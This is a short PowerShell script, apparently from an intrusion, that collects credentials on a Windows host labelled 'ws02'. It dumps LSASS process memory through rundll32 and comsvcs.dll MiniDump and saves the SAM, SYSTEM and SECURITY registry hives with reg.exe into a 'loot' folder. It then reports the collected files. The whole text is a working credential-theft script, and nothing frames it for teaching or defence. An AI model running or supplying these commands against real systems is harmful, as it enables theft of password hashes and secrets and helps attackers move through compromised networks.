$ErrorActionPreference='Continue'
$L='C:\Temp\loot\ws02'; $M="$L\mimi"; New-Item -ItemType Directory -Force $M | Out-Null
New-Item -ItemType Directory -Force "$M\hives" | Out-Null
$p=(Get-Process lsass).Id
& C:\Windows\System32\rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $p "$M\lsass.dmp" full
"RC=$LASTEXITCODE"
Start-Sleep 8
"DMP=" + (Get-Item "$M\lsass.dmp" -EA 0).Length
foreach($k in 'sam','system','security'){ $t="$M\hives\"+$k.ToUpper(); & reg.exe save "hklm\$k" $t /y | Out-Null }
"HIVES=" + ((Get-ChildItem "$M\hives" -EA 0 | Measure-Object).Count)
Get-ChildItem "$M" -Recurse | % { "$($_.Length)|$($_.FullName)" }
